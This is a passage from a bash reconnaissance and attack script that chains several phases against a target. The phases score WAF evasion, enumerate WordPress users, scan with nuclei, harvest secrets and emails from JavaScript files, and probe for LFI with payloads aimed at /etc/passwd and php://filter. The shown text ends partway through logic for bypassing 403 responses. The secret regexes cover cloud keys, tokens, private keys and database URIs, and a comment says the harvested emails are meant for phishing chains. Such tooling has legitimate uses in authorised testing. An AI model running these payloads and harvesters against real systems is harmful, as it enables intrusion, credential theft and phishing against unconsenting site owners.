        local gurl="https://$TARGET"
        curl -skI --max-time 8 "https://$TARGET" >/dev/null 2>&1 || gurl="http://$TARGET"
        log "Running GoTestWAF against $gurl (WAF detection + evasion score)..."

        # NOTE: no --quiet. It suppresses even level=error, which is exactly
        # what happened during testing and hid a hard failure behind an empty
        # file. --logLevel warn keeps the noisy per-request info lines out
        # while leaving failures visible.
        run_cmd "gotestwaf" bash -c \
          "timeout 900 '${TOOLS[gotestwaf]}' --url '$gurl' \
             --configPath '$gcfg' --testCasesPath '$gtc' \
             --reportPath '$gdir' --reportFormat json,html \
             --reportName waf-eval --noEmailReport \
             --logLevel warn < /dev/null > '$gdir/gotestwaf.log' 2>&1"
        # The score line is the actionable output: overall score plus how many
        # payloads got through. Schema (v0.5.11): .score, .url, and
        # .summary.true_positive_tests.summary.{total_sent,blocked_tests,
        # bypassed_tests}. An earlier version of this block used a recursive
        # `.. | objects` descent that just printed bare numbers (0/100/75) with
        # no labels — useless in a report, so it is addressed directly now.
        local gj
        gj=$(find "$gdir" -maxdepth 1 -name '*.json' 2>/dev/null | head -1)
        if [[ -n "$gj" && -f "$gj" ]]; then
          jq -r '
            "WAF score:        \(.score)%  (\(.url))",
            "Payloads sent:    \(.summary.true_positive_tests.summary.total_sent)",
            "Blocked by WAF:   \(.summary.true_positive_tests.summary.blocked_tests)",
            "BYPASSED WAF:     \(.summary.true_positive_tests.summary.bypassed_tests)",
            "Unresolved:       \(.summary.true_positive_tests.summary.unresolved_tests)"
          ' "$gj" 2>/dev/null
          local byp
          byp=$(jq -r '.summary.true_positive_tests.summary.bypassed_tests // 0' "$gj" 2>/dev/null)
          [[ -n "$byp" && "$byp" != "0" ]] \
            && warn "WAF BYPASSED on $byp payload(s) — treat the WAF as non-blocking here"
        fi
        head -3 "$gdir/gotestwaf.log" 2>/dev/null
      else
        warn "gotestwaf assets not found in module cache — skipping"
      fi
    fi

    if [[ -n "${TOOLS[waf-bypass]:-}" ]]; then
      log "Running waf-bypass (per-payload verdicts)..."
      local wb="$OUTDIR/scan/waf_bypass.txt"
      run_cmd "waf-bypass" bash -c \
        "timeout 900 '${TOOLS[waf-bypass]}' --host='$TARGET' --json-format \
           --no-progress --timeout=10 --threads=$(( THREADS > 10 ? 10 : THREADS )) \
           < /dev/null > '$wb' 2>&1"
      if [[ -s "$wb" ]]; then
        # Emits exactly ONE JSON object whose verdicts live in four map keys.
        # It is single-line, so a line-oriented grep sees nothing useful — it
        # has to be parsed as JSON.
        jq -r '
          "WAF bypass verdicts for \(.TARGET)",
          "  BYPASSED (evasion worked): \(.BYPASSED|length)",
          "  FAILED   (errored):       \(.FAILED|length)",
          "  FALSED   (false pos):     \(.FALSED|length)",
          "  PASSED   (not blocked):   \(.PASSED|length)"
        ' "$wb" 2>/dev/null || warn "waf-bypass output was not parseable JSON"
      fi
    fi
  else
    info "WAF evasion scoring skipped — available in -m full (sends attack payloads)"
  fi

  # Record that this phase genuinely executed (see phase_stat).
  phase_done "waf"
}

# ============================================================================
#  PHASE 10 — CMS / TECH FINGERPRINTING
# ============================================================================
phase_fingerprint() {
  echo -e "\n${BOLD}${BLUE}══════════ PHASE 10: FINGERPRINTING ══════════${NC}"

  if [[ -n "${TOOLS[whatweb]}" ]]; then
    run_cmd "whatweb" bash -c "${TOOLS[whatweb]} -v --color=never https://$TARGET > $OUTDIR/scan/whatweb.txt 2>&1"
    head -10 "$OUTDIR/scan/whatweb.txt" 2>/dev/null
  fi

  # WordPress check
  if curl -sk --connect-timeout 5 --max-time 15 "https://$TARGET/wp-login.php" -o /dev/null -w "%{http_code}" 2>/dev/null | grep -q 200; then
    warn "WordPress detected!"
    log "Enumerating WordPress..."
    curl -sk --connect-timeout 5 --max-time 15 "https://$TARGET/wp-json/wp/v2/users" 2>/dev/null | jq '.[].name' > "$OUTDIR/scan/wp_users.txt" 2>/dev/null
    curl -sk --connect-timeout 5 --max-time 15 "https://$TARGET/?rest_route=/wp/v2/plugins" 2>/dev/null | jq '.[].name' > "$OUTDIR/scan/wp_plugins.txt" 2>/dev/null
    [[ -s "$OUTDIR/scan/wp_users.txt" ]] && { warn "WP Users:"; cat "$OUTDIR/scan/wp_users.txt"; }
  fi

  # Joomla check
  if curl -sk --connect-timeout 5 --max-time 15 "https://$TARGET/administrator/" -o /dev/null -w "%{http_code}" 2>/dev/null | grep -q 200; then
    curl -sk --connect-timeout 5 --max-time 15 "https://$TARGET/manifest.xml" 2>/dev/null | head -20 > "$OUTDIR/scan/joomla.xml"
    warn "Possible Joomla"
  fi

  # Drupal check
  if curl -sk --connect-timeout 5 --max-time 15 "https://$TARGET/core/misc/drupal.js" -o /dev/null -w "%{http_code}" 2>/dev/null | grep -q 200; then
    warn "Drupal detected"
  fi

  # Record that this phase genuinely executed (see phase_stat).
  phase_done "fingerprint"
}

# ============================================================================
#  PHASE 11 — NUCLEI VULNERABILITY SCANNING
# ============================================================================
# find_nuclei_templates — echo the first directory that actually CONTAINS
# templates, or fail silently.
#
# nuclei v3 stores templates in the XDG data dir (~/.local/nuclei-templates),
# NOT in ~/nuclei-templates. The old hardcoded `-t "$HOME/nuclei-templates/"`
# pointed at a directory that does not exist here, so the engine loaded zero
# templates, finished in ~2 seconds against 36 URLs, wrote an empty output
# file, and REPORT.md showed "Vulnerabilities | 0". A wrong template path and
# a genuinely clean target are indistinguishable in the output — which is why
# the caller counts templates BEFORE trusting any zero.
find_nuclei_templates() {
  local cand
  for cand in "${NUCLEI_TEMPLATES:-}" \
              "$HOME/.local/nuclei-templates" \
              "$HOME/nuclei-templates" \
              "/usr/share/nuclei-templates" \
              "/usr/local/share/nuclei-templates"; do
    [[ -n "$cand" && -d "$cand" ]] || continue
    [[ -n "$(find "$cand" -name '*.yaml' -print -quit 2>/dev/null)" ]] || continue
    printf '%s\n' "$cand"
    return 0
  done
  return 1
}

phase_nuclei() {
  echo -e "\n${BOLD}${BLUE}══════════ PHASE 11: VULNERABILITY SCAN ══════════${NC}"
  local LIVE="$OUTDIR/live/urls.txt"
  if [[ ! -s "$LIVE" ]]; then
    warn "No live URLs — skipping nuclei"
    phase_skip "nuclei" "no live URLs"
    return 0
  fi
  if [[ -z "${TOOLS[nuclei]}" ]]; then
    warn "nuclei not installed — skipping"
    phase_skip "nuclei" "nuclei not installed"
    return 0
  fi

  local NLOG="$OUTDIR/logs/nuclei.log"
  : > "$NLOG"

  # Update templates (best effort — a failed update must not abort the phase,
  # but it must not be silently invisible either).
  log "Updating nuclei templates..."
  if ! "${TOOLS[nuclei]}" -update-templates -silent >> "$NLOG" 2>&1; then
    warn "  template update reported a problem — see logs/nuclei.log"
  fi

  # Resolve the template directory the binary will REALLY use, then COUNT the
  # templates it will REALLY load. `nuclei -tl` resolves filters exactly the
  # way a scan does, so a 0 here means the scan would be a no-op.
  local tdir tcount=0
  local targs=()
  tdir=$(find_nuclei_templates || true)
  [[ -n "$tdir" ]] && targs+=(-t "$tdir")
  tcount=$("${TOOLS[nuclei]}" "${targs[@]}" -tl 2>/dev/null | awk '/\.ya?ml$/ { n++ } END { print n + 0 }')

  if [[ "$tcount" -eq 0 ]]; then
    err "nuclei resolved 0 templates — refusing to report this as 'clean'"
    warn "  checked: \$NUCLEI_TEMPLATES, ~/.local/nuclei-templates, ~/nuclei-templates,"
    warn "          /usr/share/nuclei-templates"
    warn "  fix    : nuclei -update-templates   (or NUCLEI_TEMPLATES=/path recon.sh …)"
    phase_skip "nuclei" "0 templates resolved"
    return 0
  fi
  info "nuclei templates available: $tcount${tdir:+ (from $tdir)}"

  # Critical + high severity
  log "Running nuclei (critical/high/medium)..."
  "${TOOLS[nuclei]}" -l "$LIVE" -severity critical,high,medium \
    "${targs[@]}" -nc -silent -stats \
    -o "$OUTDIR/vulns/nuclei_findings.txt" >> "$NLOG" 2>&1 < /dev/null

  # An empty findings file is only a real result if the engine actually ran.
  # Previously every error was thrown away by `2>/dev/null`, so a crashed scan
  # and a clean scan produced identical output.
  if [[ ! -s "$OUTDIR/vulns/nuclei_findings.txt" ]] && \
     grep -qiE 'error|failed|fatal|no templates|cannot|panic' "$NLOG" 2>/dev/null; then
    err "nuclei produced no findings AND logged an engine error"
    warn "  last lines of logs/nuclei.log:"
    grep -iE 'error|failed|fatal|no templates|cannot|panic' "$NLOG" 2>/dev/null | tail -3 | sed 's/^/    /'
    phase_skip "nuclei" "engine error (see logs/nuclei.log)"
    return 0
  fi

  local vc=$(count_lines "$OUTDIR/vulns/nuclei_findings.txt")
  if [[ "$vc" -gt 0 ]]; then
    err "Found $vc potential vulnerabilities!"
    echo ""
    cat "$OUTDIR/vulns/nuclei_findings.txt"
  else
    info "No nuclei findings (verified: $tcount templates loaded)"
  fi

  # Exposed panels / tech detection
  log "Scanning for exposed panels..."
  "${TOOLS[nuclei]}" -l "$LIVE" -tags panel,exposure,config "${targs[@]}" -nc -silent \
    -o "$OUTDIR/vulns/exposed_panels.txt" >> "$NLOG" 2>&1 < /dev/null

  # Record that this phase genuinely executed (see phase_stat).
  phase_done "nuclei"
}

# ---------------------------------------------------------------------------
# Address harvesting helpers
# ---------------------------------------------------------------------------
# EMAIL_RE — one definition, used by both the JS-body scan and the URL sweep.
# Kept deliberately loose: a few false positives cost a minute of triage, while
# a tight pattern silently drops real addresses at the unusual-TLD boundary.
EMAIL_RE='[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}'

# harvest_url_emails <outfile | ->
# Pull addresses out of URLs already collected by Phase 4. This is free —
# query strings and path segments already carry them, so no request is made.
# `-` writes to stdout, which is how the JS-body results merge with these.
harvest_url_emails() {
  local dest="$1" src="$OUTDIR/urls/all_urls.txt"
  if [[ ! -s "$src" ]]; then
    [[ "$dest" == "-" ]] || : > "$dest"
    return 0
  fi
  if [[ "$dest" == "-" ]]; then
    grep -oiE -- "$EMAIL_RE" "$src" 2>/dev/null | tr 'A-Z' 'a-z'
  else
    grep -oiE -- "$EMAIL_RE" "$src" 2>/dev/null | tr 'A-Z' 'a-z' | sort -u > "$dest"
  fi
  return 0
}

# ============================================================================
#  PHASE 12 — CRAWLING FOR JS SECRETS
# ============================================================================
phase_js_secrets() {
  echo -e "\n${BOLD}${BLUE}══════════ PHASE 12: JS SECRET EXTRACTION ══════════${NC}"
  local JSF="$OUTDIR/urls/js_files.txt"

  # `creds/` was created by the directory-structure block and never written to
  # — dead structure. It now holds the two things worth pulling out separately:
  # addresses (for phishing/recon chains) and raw secret VALUES (deduplicated,
  # so one key repeated across 40 bundles is one line). Set up before any early
  # return so the report's rows always have a real file to count.
  local CREDDIR="$OUTDIR/creds"
  local EMAILS="$CREDDIR/emails.txt"
  local KEYS="$CREDDIR/keys.txt"
  local SECRET_OUT="$OUTDIR/vulns/js_secrets.txt"
  mkdir -p "$CREDDIR" "$(dirname "$SECRET_OUT")"
  : > "$EMAILS"; : > "$KEYS"; : > "$SECRET_OUT"

  if [[ ! -s "$JSF" ]]; then
    info "No JS files to analyze"
    # Emails also appear inside collected URLs (query strings, path segments)
    # and that costs zero requests, so harvest them even with no JS to fetch.
    harvest_url_emails "$EMAILS"
    # If URL discovery ran, this phase really did evaluate its input and found
    # nothing — that is a genuine 0, not a skip. If URL discovery never ran in
    # this mode, leave the marker absent so the report says "skipped" instead
    # of implying the target was checked and came back clean.
    [[ -f "$RAN_DIR/ran_urls" ]] && phase_done "js_secrets"
    return 0
  fi

  local PATTERNS=(
    'AKIA[0-9A-Z]{16}'
    'AIza[0-9A-Za-z_-]{35}'
    'sk-[a-zA-Z0-9]{20,}'
    'ghp_[a-zA-Z0-9]{36}'
    'glpat-[a-zA-Z0-9_-]{20}'
    'xox[bp]-[a-zA-Z0-9-]{10,}'
    'eyJ[a-zA-Z0-9_-]{10,}\.[a-zA-Z0-9_-]{10,}\.[a-zA-Z0-9_-]{10,}'
    '-----BEGIN (RSA|DSA|EC|OPENSSH) PRIVATE KEY-----'
    'password["\s:=]+["\s]*[^"\s]+'
    'api[_-]?key["\s:=]+["\s]*[^"\s]+'
    'secret["\s:=]+["\s]*[^"\s]+'
    'token["\s:=]+["\s]*[^"\s]+'
    'firebase.*\.firebaseapp\.com'
    'https?://[a-zA-Z0-9_-]+\.supabase\.co'
    'mongodb(\+srv)?://[^"]+'
    'redis://[^"]+'
    'amqp://[^"]+'
    'mysql://[^"]+'
    'postgres(ql)?://[^"]+'
  )

  local combined_pattern=$(IFS='|'; echo "${PATTERNS[*]}")

  # Per-job scratch dir for the email harvest: N background subshells sharing
  # one >> file can interleave and corrupt lines, separate files cannot.
  local CTMP
  CTMP=$(mktemp -d "$CREDDIR/.harvest.XXXXXX") || CTMP="$CREDDIR/.harvest.$$"
  mkdir -p "$CTMP"

  while read -r jsurl; do
    [[ -z "$jsurl" ]] && continue
    (
      content=$(curl -sk --max-time 10 "$jsurl" 2>/dev/null)
      [[ -z "$content" ]] && exit 0
      echo "$content" | grep -oE "$combined_pattern" | sort -u | while read -r m; do
        echo "$jsurl => $m" >> "$SECRET_OUT"
      done
      echo "$content" | grep -oiE "$EMAIL_RE" | tr 'A-Z' 'a-z' | sort -u > "$CTMP/mail.$BASHPID" 2>/dev/null
    ) &
  done < <(head -30 "$JSF")
  wait

  # Merge emails found in JS bodies with the free ones hiding in collected URLs.
  { cat "$CTMP"/mail.* 2>/dev/null; harvest_url_emails -; } | grep -vE '^$' | sort -u > "$EMAILS"
  rm -rf "$CTMP"

  # Strip the "url => " prefix so each secret stands alone.
  if [[ -s "$SECRET_OUT" ]]; then
    awk -F' => ' 'NF>1 { print $NF }' "$SECRET_OUT" | sort -u > "$KEYS"
  else
    : > "$KEYS"
  fi

  local sc=$(count_lines "$SECRET_OUT")
  if [[ "$sc" -gt 0 ]]; then
    err "Found $sc potential secrets in JS files!"
    head -30 "$SECRET_OUT"
  else
    info "No secrets found in JS files"
  fi
  info "creds/: $(count_lines "$KEYS") unique secret value(s), $(count_lines "$EMAILS") email(s)"

  # Record that this phase genuinely executed (see phase_stat).
  phase_done "js_secrets"
}

# ============================================================================
#  PHASE 13 — PARAM FUZZING / LFI / XSS PROBE
# ============================================================================
phase_params() {
  echo -e "\n${BOLD}${BLUE}══════════ PHASE 13: PARAMETER TESTING ══════════${NC}"
  local PARAMS="$OUTDIR/urls/parameters.txt"
  local LIVE="$OUTDIR/live/urls.txt"
  [[ -s "$PARAMS" || -s "$LIVE" ]] || return 0

  # LFI test on any parameter
  log "Quick LFI probe..."
  local LFI_OUT="$OUTDIR/vulns/lfi_candidates.txt"
  : > "$LFI_OUT"

  local LFI_PAYLOADS=(
    "../../../../etc/passwd"
    "....//....//....//etc/passwd"
    "/etc/passwd%00"
    "..%2f..%2f..%2f..%2fetc%2fpasswd"
    "..%252f..%252f..%252fetc%252fpasswd"
    "file:///etc/passwd"
    "php://filter/convert.base64-encode/resource=index"
  )

  while read -r base; do
    for p in "${LFI_PAYLOADS[@]}"; do
      encoded=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$p'))" 2>/dev/null)
      (
        resp=$(curl -sk --max-time 6 "${base}?file=${encoded}&path=${encoded}&page=${encoded}&inc=${encoded}&doc=${encoded}&template=${encoded}" 2>/dev/null)
        if echo "$resp" | grep -qE 'root:x:0:0:|daemon:.*:/bin'; then
          echo "LFI_VULN: ${base}?param=${p}" >> "$LFI_OUT"
        fi
      ) &
    done
  done < <(head -20 "$LIVE" 2>/dev/null)
  wait

  local lc=$(count_lines "$LFI_OUT")
  [[ "$lc" -gt 0 ]] && { err "LFI candidates: $lc"; cat "$LFI_OUT"; } || info "No LFI detected"

  # Record that this phase genuinely executed (see phase_stat).
  phase_done "params"
}

# ============================================================================
#  PHASE 14 — JS ANALYSIS FOR ENDPOINTS
# ============================================================================
# js_extract_endpoints — read JS text on stdin, print normalized endpoint
# candidates one per line, sorted and unique.
#
# WHY BARE TOKENS COUNT: minified bundles routinely emit endpoints outside
# any quotes (`fetch(/api/v1/items)`, template literals, strings rebuilt by
# concatenation), and the old quoted-only pattern matched none of them — that
# is how 138 JS files produced "JS endpoints found: 0". A bare token must
# still START WITH `/`; a bare `api` is an identifier, not a path reference.
#
# WHY THE NOISE IS EXCLUDED: JS source is full of `/`-leading text nobody can
# visit — comment delimiters (`//`, `/*`, `*/`), full URLs (for an endpoint
# the path is the interesting part; the host is the target itself), and regex
# literals which append a single-letter flag (`/users/g` → `/users`). Left
# in, each one inflates the count with something a reader cannot click.
js_extract_endpoints() {
  awk '
    BEGIN { QS = sprintf("%c", 39) }   # single quote; keeps it out of this
                                       # single-quoted shell program
    # Strip regex-flag letters (`g i m s u y d`) after the final slash, but
    # ONLY when the WHOLE tail after that slash is flag letters: an unquoted
    # `/users/g` or `/api/list/i` is a regex literal and loses its flags,
    # while `/api/v1/users` keeps its "s" (u-s-e-r-s is not all flags). The
    # ambiguity with a real path such as `/api/v1/d` is inherent; the rule is
    # biased so a real endpoint is rarely mangled. Applied to BARE tokens
    # only (see emit) — a quoted "/api/y" is a string, and "y" must not eat
    # the last segment of a real path.
    function deflag(t) {
      if (t ~ /^\/.*\/[gimsuyd]+$/) sub(/\/[gimsuyd]+$/, "", t)
      return t
    }
    # bare=1 for tokens found outside quotes (regex-literal territory),
    # bare=0 for quoted string content (never a regex: no flag stripping).
    function emit(t, bare) {
      if (bare) t = deflag(t)
      if (length(t) < 3) return              # "/x", "//", "/*", "/g" are noise
      if (substr(t, 1, 1) != "/") return     # not an absolute path
      if (t == "//" || t == "/*" || t == "*/") return
      if (t ~ /\/\*|\*\//) return            # comment delimiters inside token
      if (bare && t ~ /^\/[gimsuyd]+$/) return  # bare flag token: /g, /gi, /m
      if (t ~ /^\/\//) return                # comment / protocol-relative
      if (t ~ /https?:\/\//) return          # full URLs are not endpoints
      print t
    }
    # Bare absolute-path tokens inside a piece of text (used both for text
    # outside quotes and for quoted strings that do NOT themselves start
    # with "/" — e.g. `${base}/api/x`, where only `/api/x` is extractable).
    # RSTART/RLENGTH are GLOBAL in awk: save them into the extra parameters
    # (awk locals) before emit() runs, or any nested match() would clobber
    # the positions of the loop above and the outer loop would never shrink
    # its input (an infinite loop found while building the unit tests).
    # NOTE: no apostrophes anywhere in this awk program — it is embedded in
    # a single-quoted shell string.
    function bare_scan(s, rs, rl) {
      while (match(s, /\/[a-zA-Z0-9_\/.?&=-]+/)) {
        rs = RSTART; rl = RLENGTH
        emit(substr(s, rs, rl), 1)
        s = substr(s, 1, rs - 1) " " substr(s, rs + rl)
      }
    }
    # Consume a quoted region: if its content starts with "/", emit it whole
    # and REMOVE it from the line — re-scanning it would split a template
    # like /api/user/${id}/profile at the "$" and also emit the useless
    # prefix "/api/user/". If it does not start with "/", bare-scan it
    # instead (paths embedded in longer strings still count), then remove.
    function consume(content) {
      if (substr(content, 1, 1) == "/") emit(content, 0)   # quoted: not a regex
      else bare_scan(content)
    }
    {
      line = $0
      sub(/\r$/, "", line)
      # rs/rl must be captured BEFORE consume() — it calls match() through
      # bare_scan(), which overwrites the globals (infinite-loop bug found
      # by the unit tests: the rebuild kept re-matching the same region).
      while (match(line, /"[^"]*"|`[^`]*`/)) {
        rs = RSTART; rl = RLENGTH
        consume(substr(line, rs + 1, rl - 2))
        line = substr(line, 1, rs - 1) " " substr(line, rs + rl)
      }
      while (match(line, QS "[^" QS "]*" QS)) {
        rs = RSTART; rl = RLENGTH
        consume(substr(line, rs + 1, rl - 2))
        line = substr(line, 1, rs - 1) " " substr(line, rs + rl)
      }
      bare_scan(line)                        # everything left unquoted
    }
  ' | sort -u
}

phase_js_endpoints() {
  echo -e "\n${BOLD}${BLUE}══════════ PHASE 14: JS ENDPOINT EXTRACTION ══════════${NC}"
  local JSF="$OUTDIR/urls/js_files.txt"
  if [[ ! -s "$JSF" ]]; then
    # Same rationale as phase_js_secrets: with upstream URL discovery having
    # run, an empty JS list is a real 0 rather than a skip.
    [[ -f "$RAN_DIR/ran_urls" ]] && phase_done "js_endpoints"
    return 0
  fi

  local ENDPOINTS="$OUTDIR/urls/js_endpoints.txt"
  : > "$ENDPOINTS"

  # Fetch EVERY listed file — the old `head -30` silently dropped 108 of 138
  # files on the reviewed run, so the phase could only ever report a fraction
  # of what upstream discovery found.
  #
  # Concurrency is bounded by $THREADS. URLs are untrusted input, so they
  # travel NUL-delimited into `xargs -0` (a URL with spaces/globs can never
  # word-split) and reach curl as the quoted "$1" inside `sh -c`. Each fetch
  # lands in its own temp file: concurrent workers appending to one shared
  # file could interleave bytes mid-line, corrupting each other's bodies.
  # The extractor is a bash function and cannot run inside `sh -c`, so fetch
  # and extract are two steps — every body still goes through
  # js_extract_endpoints below, which is the single extraction path.
  local threads tmpdir f
  threads=${THREADS:-1}
  (( threads > 0 )) || threads=1
  tmpdir=$(mktemp -d "${TMPDIR:-/tmp}/recon-jsep.XXXXXX") || tmpdir="/tmp/recon-jsep.$$"
  # Workers read the temp dir from the environment (exported, not positional,
  # so `xargs -n 1` keeps exactly one URL per worker).
  RECON_JS_TMP="$tmpdir"
  export RECON_JS_TMP
  # -r: an all-empty list must not run the worker once with no argument.
  while IFS= read -r jsurl; do
    jsurl=${jsurl%$'\r'}
    [[ -z "$jsurl" ]] && continue
    printf '%s\0' "$jsurl"
  done < "$JSF" | xargs -r -0 -P "$threads" -n 1 sh -c '
    url=$1
    # Checksum the URL for the temp filename instead of using any path
    # component of it: the URL is attacker-influenced and must never reach
    # the filesystem unescaped (../ etc.).
    id=$(printf %s "$url" | cksum | tr " " "-")
    curl -sk --max-time 10 "$url" > "${RECON_JS_TMP}/$id.body" 2>/dev/null
  ' sh

  for f in "$tmpdir"/*.body; do
    [[ -f "$f" ]] || continue
    js_extract_endpoints < "$f" >> "$ENDPOINTS"
  done
  rm -rf "$tmpdir"

  sort -u "$ENDPOINTS" -o "$ENDPOINTS"
  info "JS endpoints found: $(count_lines "$ENDPOINTS")"

  # Record that this phase genuinely executed (see phase_stat).
  phase_done "js_endpoints"
}

# ---------------------------------------------------------------------------
# nomore403 payload folder
# ---------------------------------------------------------------------------
# `go install github.com/devploit/nomore403@latest` ships the *binary only*.
# Every payload-backed technique then dies with:
#
#   [!] Skipping headers technique: open payloads/headers: no such file or directory
#
# leaving only `unicode` and `http-versions` working — a tool that LOOKS
# installed and reports success while silently doing 2 of 8 techniques.
# The payloads live in the module cache (read-only, but readable) and next to
# a normal git clone. Prefer a real clone, fall back to the module cache.
# find_gotestwaf_assets -> prints "<configPath>\t<testCasesPath>", or returns 1.
# gotestwaf defaults both --configPath and --testCasesPath to paths RELATIVE TO
# THE CURRENT DIRECTORY ("config.yaml", "testcases"). Neither exists in the
# launch directory, so without this the tool aborts before sending a single
# request. They ship inside the module cache instead.
find_gotestwaf_assets() {
  local root
  for root in "$HOME"/go/pkg/mod/github.com/wallarm/gotestwaf@*; do
    [[ -f "$root/config.yaml" && -d "$root/testcases" ]] || continue
    printf '%s\t%s\n' "$root/config.yaml" "$root/testcases"
    return 0
  done
  return 1
}

# find_cloakquest3r -> prints the path to cloakquest3r.py, or returns 1.
# CloakQuest3r is a cloned repo rather than an installed binary, so it cannot
# go through check_tool()/TOOLS like everything else — it needs its own probe.
find_cloakquest3r() {
  local c
  for c in \
    "$HOME/Tools/CloakQuest3r/cloakquest3r.py" \
    "$HOME/CloakQuest3r/cloakquest3r.py" \
    "$HOME/tools/CloakQuest3r/cloakquest3r.py" \
    "./CloakQuest3r/cloakquest3r.py"
  do
    [[ -f "$c" ]] || continue
    # Must at least parse — a truncated clone would otherwise blow up mid-phase.
    python3 -c "import ast,sys; ast.parse(open(sys.argv[1]).read())" "$c" 2>/dev/null || continue
    printf '%s\n' "$c"
    return 0
  done
  return 1
}

find_nomore403_payloads() {
  local bin="${TOOLS[nomore403]:-}" dir=""
  [[ -n "$bin" ]] && dir=$(dirname "$bin")

  local candidates=(
    "$dir/payloads"
    "$HOME/nomore403/payloads"
    "$HOME/Tools/nomore403/payloads"
    "./nomore403/payloads"
  )
  # Module cache path embeds the version, so glob for it.
  local m
  for m in "$HOME"/go/pkg/mod/github.com/devploit/nomore403@*/payloads; do
    [[ -d "$m" ]] && candidates+=("$m")
  done

  local c
  for c in "${candidates[@]}"; do
    if [[ -f "$c/httpmethods" && -f "$c/headers" ]]; then
      echo "$c"
      return 0
    fi
  done
  return 1
}

# b403_try <label> <target_url> [curl-args...]
# Judge ONE mutation against two controls held in the caller's scope.
#
# This is a top-level function rather than a nested one on purpose: the caller
# is exported to a fresh `bash` by xargs, and a function defined *inside* it
# would not be inherited. It reads $url/$out/$tmp (original, output file,
# scratch dir) and $bcode/$bmd5/$rmd5 (refusal status, refusal body md5,
# front-page md5) from bypass403_one's locals through bash's dynamic scoping.
#
# Writes `<url>\t<VERDICT>\t<detail>` only when the mutation produced a 2xx —
# a 403 that stays 403 is not worth a line. Returns 0 only for VERIFIED.
b403_try() {
  local label="$1" target="$2"; shift 2
  local body="$tmp/body" r code size eff md5 p0 p1 n0 n1

  # -L so a 3xx is judged by whatever it finally serves: a redirect to /login
  # must not be recorded as success just because it was never followed.
  r=$(curl -sk -o "$body" --max-time 8 -L --max-redirs 3 \
        -w $'%{http_code}\t%{size_download}\t%{url_effective}' \
        "$@" "$target" 2>/dev/null)
  IFS=$'\t' read -r code size eff <<< "$r"

  # 1. Only a success status can be a bypass. This also drops 302 -> /login:
  #    that is authentication, not access.
  [[ "$code" =~ ^2[0-9][0-9]$ ]] || return 1

  # 2. Zero bytes. OPTIONS -> 204 only advertises an allowed method; nothing
  #    was read, so there is nothing to report as read.
  if [[ ! -s "$body" ]]; then
    printf '%s\tREJECT-EMPTY\t%s: %s -> %s, 0 bytes\n' \
      "$url" "$label" "$bcode" "$code" >> "$out"
    return 1
  fi

  md5=$(md5sum < "$body" | cut -d' ' -f1)

  # 3. Byte-identical to the refusal: only the status moved.
  if [[ -n "$bmd5" && "$md5" == "$bmd5" ]]; then
    printf '%s\tREJECT-DENIAL-BODY\t%s: %s -> %s, same bytes as the denial\n' \
      "$url" "$label" "$bcode" "$code" >> "$out"
    return 1
  fi

  # 4. Byte-identical to the site's front page: the router showed its index.
  if [[ -n "$rmd5" && "$md5" == "$rmd5" ]]; then
    printf '%s\tREJECT-HOMEPAGE\t%s: %s -> %s, site front page\n' \
      "$url" "$label" "$bcode" "$code" >> "$out"
    return 1
  fi

  # 5. We did not end up on the path we asked about. `/admin/..` normalising
  #    somewhere else means we were served a *different* resource — not that
  #    /admin was unlocked.
  p0=$(printf '%s' "$target"   | sed -E 's|^[a-zA-Z]+://[^/]+||; s|[?#].*||')
  p1=$(printf '%s' "${eff:-$target}" | sed -E 's|^[a-zA-Z]+://[^/]+||; s|[?#].*||')
  n0="${p0%/}"; n1="${p1%/}"
  if [[ -n "$p1" && "$p1" != "$p0" && "$n1" != "$n0" ]]; then
    if [[ -n "$n0" && "${n1##*/}" == "${n0##*/}" ]]; then
      printf '%s\tREJECT-NORMALIZED\t%s: %s is the same resource as %s\n' \
        "$url" "$label" "$p1" "$p0" >> "$out"
    else
      printf '%s\tREJECT-REDIRECTED\t%s: lands on %s, not %s\n' \
        "$url" "$label" "$p1" "$p0" >> "$out"
    fi
    return 1
  fi

  printf '%s\tVERIFIED\t%s: %s -> %s, %s bytes; matches neither the denial nor the front page\n' \
    "$url" "$label" "$bcode" "$code" "$size" >> "$out"
  return 0
}

# bypass403_one <url> <outfile>
# Bounded curl mutation set. A *status change is not evidence of a bypass* —
# three false positives on the Nov-4 run all came from recording the code and
# never looking at the body:
#     OPTIONS -> 204   an advertised method, zero bytes
#     GET /..  -> 200  normalised straight to the public front page
#     <verb>   -> 302  straight to /login (followed: it becomes 200)
# So every mutation is replayed WITH its body and judged against two controls
# taken from the same host: the refused path's own denial body, and the site's
# front page. VERIFIED requires a 2xx whose bytes are neither control.
# Every rejected candidate keeps its own line and reason, so the filter is
# auditable rather than invisible.
#
# DELETE is deliberately omitted: on a 403 path it is the one verb with any
# chance of destroying data, and every other verb covers the same parser
# disagreement that makes 403s bypassable in the first place.
bypass403_one() {
  local url="$1" out="$2"
  local tmp base bcode bsize bmd5="" rmd5="" upath slashpath

  tmp=$(mktemp -d "${TMPDIR:-/tmp}/recon-b403.XXXXXX" 2>/dev/null) || return 0

  # --- control 1: what this exact path returns when refused ---------------
  base=$(curl -sk -o "$tmp/base" --max-time 8 \
           -w $'%{http_code}\t%{size_download}' "$url" 2>/dev/null)
  IFS=$'\t' read -r bcode bsize <<< "$base"
  # Only worth mutating things that are actively refusing us.
  if [[ ! "$bcode" =~ ^(401|403|405|407|451)$ ]]; then
    rm -rf "$tmp"; return 0
  fi
  [[ -s "$tmp/base" ]] && bmd5=$(md5sum < "$tmp/base" | cut -d' ' -f1)

  # --- control 2: the site's own front page -------------------------------
  local scheme="${url%%://*}" rest="${url#*://}" root
  root="$scheme://${rest%%/*}/"
  if [[ "$root" != "$url" ]]; then
    curl -sk -o "$tmp/root" --max-time 8 "$root" 2>/dev/null
    [[ -s "$tmp/root" ]] && rmd5=$(md5sum < "$tmp/root" | cut -d' ' -f1)
  fi

  # --- methods ------------------------------------------------------------
  # HEAD is asked with -I rather than -X HEAD: with -X HEAD curl waits for a
  # body that never arrives and burns the whole timeout. Its empty body is
  # then rejected by b403_try as REJECT-EMPTY instead of being read as a 200.
  local m
  for m in HEAD OPTIONS POST PUT PATCH TRACE; do
    if [[ "$m" == "HEAD" ]]; then
      b403_try "$m" "$url" -I
    else
      b403_try "$m" "$url" -X "$m"
    fi
  done

  # --- headers: proxy/origin disagreement ---------------------------------
  # @PATH@ is substituted with the refused path itself. The original set used
  # a literal `/`, which makes the server serve its homepage instead of the
  # protected resource — proving only that `/` is public. Carrying the real
  # path (and a trailing-slash variant of it) is what a proxy honouring
  # X-Original-URL actually has to disagree with the origin about.
